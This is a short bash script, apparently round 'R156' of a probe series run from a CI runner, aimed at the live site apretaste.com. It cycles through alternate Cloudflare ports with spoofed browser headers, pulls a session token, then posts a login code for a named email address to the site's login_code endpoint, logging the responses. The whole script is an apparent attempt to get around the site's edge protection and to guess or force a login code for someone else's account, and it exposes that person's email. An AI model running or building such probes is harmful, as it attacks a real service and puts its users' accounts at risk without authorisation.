#!/bin/bash
# R156 shadow-port probe (HTTPS alternate Cloudflare ports) from GH runner
TAG=${1:-runner}
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36'
for P in 443 8443 2053 2083 2087 2096; do
  INIT=$(curl -s -m 20 -X POST "https://apretaste.com:${P}/api/v1/init" -H 'Content-Type: application/json' -H "User-Agent: $UA" -H 'Accept: application/json, text/plain, */*' -H 'Accept-Language: es-ES,es;q=0.9' -H 'Origin: https://apretaste.com' -H 'Referer: https://apretaste.com/' -d '{}' -w '\n__ST__%{http_code} %{size_download} %{time_connect} %{remote_ip}')
  ST=$(echo "$INIT" | tail -1)
  SID=$(echo "$INIT" | head -1 | python3 -c 'import sys,json;print(json.load(sys.stdin).get("token",""))' 2>/dev/null)
  echo "R156 PORT=$P INIT $ST SID=${SID:0:8} BODY=$(echo "$INIT" | head -1 | head -c 160 | tr '\n' ' ')"
  LC=$(curl -s -m 20 -X POST "https://apretaste.com:${P}/api/v1/login_code" -H 'Content-Type: application/json' -H "User-Agent: $UA" -H 'Accept: application/json, text/plain, */*' -H 'Accept-Language: es-ES,es;q=0.9' -H 'Origin: https://apretaste.com' -H 'Referer: https://apretaste.com/' -H "X-App-Token: ${SID}" -H "Cookie: sid=${SID}" -d '{"email":"willia.mbera.coz@googlemail.com","code":"00000"}' -w '\n__ST__%{http_code} %{size_download} %{time_connect} %{remote_ip}')
  echo "R156 PORT=$P LOGIN_CODE $(echo "$LC" | tail -1) TITLE=$(echo "$LC" | grep -o '<title>[^<]*' | head -1) BODY=$(echo "$LC" | head -1 | head -c 200 | tr '\n' ' ')"
  sleep 0.6
done
